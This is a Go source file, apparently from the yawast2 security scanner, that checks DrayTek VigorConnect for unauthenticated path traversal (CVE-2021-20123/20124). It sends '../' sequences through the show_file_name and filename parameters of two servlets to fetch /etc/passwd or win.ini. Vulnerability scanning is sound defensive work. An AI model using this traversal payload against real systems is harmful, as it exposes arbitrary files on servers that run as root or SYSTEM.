package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(VigorConnect{}) }

const (
	ruleVigorConnectDownload = "app.vigorconnect.cve-2021-20123"
	ruleVigorConnectWeb      = "app.vigorconnect.cve-2021-20124"
)

// winINI is the first line of Windows' own win.ini.
var winINI = regexp.MustCompile(`(?m)^; for 16-bit app support\r?$`)

// VigorConnect checks DrayTek's VigorConnect, which manages its routers,
// for two pages that give any file to anyone, with no sign-in (up to
// 1.6.0-B3, fixed in 1.6.1): DownloadFileServlet's show_file_name
// (CVE-2021-20123) and WebServlet's filename (CVE-2021-20124) are followed
// through "../". The program runs as root or SYSTEM. The probe reads
// /etc/passwd, or Windows' win.ini. Validated on 1.5.2 and 1.6.1 (fixed) in
// test/labs/vigorconnect.
type VigorConnect struct{}

func (VigorConnect) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.vigorconnect",
		Name: "DrayTek VigorConnect file read (CVE-2021-20123, CVE-2021-20124)",
		Description: "On DrayTek VigorConnect, asks its two file download pages for /etc/passwd or win.ini through ../ " +
			"segments: the file in the answer means anyone reads any file.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "draytek", "vigorconnect", "traversal", "lfi"},
		Rules:         []string{ruleVigorConnectDownload, ruleVigorConnectWeb},
	}
}

func (VigorConnect) Run(ctx context.Context, env *engine.Env) error {
	found := false
	for _, ex := range pages(env) {
		found = found || (isHTML(ex) && bytes.Contains(ex.Body, []byte("<title>VigorConnect")))
	}
	if !found {
		return nil
	}
	up := strings.Repeat("../", 10)
	for _, page := range []struct {
		rule, path, param string
		query             url.Values
	}{
		{ruleVigorConnectDownload, "/ACSServer/DownloadFileServlet", "show_file_name", url.Values{"type": {"uploadfile"}, "path": {"yawast"}}},
		{ruleVigorConnectWeb, "/ACSServer/WebServlet", "filename", url.Values{"act": {"getMapImg_acs2"}}},
	} {
		for _, file := range []struct {
			name string
			line *regexp.Regexp
		}{{"etc/passwd", passwdLine}, {"windows/win.ini", winINI}} {
			page.query.Set(page.param, up+file.name)
			ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: page.path, RawQuery: page.query.Encode()}).String())
			if err != nil {
				return err
			}
			m := file.line.Find(ex.Body)
			if m == nil {
				continue
			}
			ev := ex.Evidence()
			ev.Payload, ev.Highlight = up+file.name, string(m)
			ev.Data = map[string]string{"shown": page.path + " gave /" + file.name + ", with no sign-in"}
			env.Emit(finding.Finding{RuleID: page.rule, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: page.path}).String(), Method: http.MethodGet,
					Parameter: page.param, ParameterIn: "query"}, Evidence: ev})
			break
		}
	}
	return nil
}
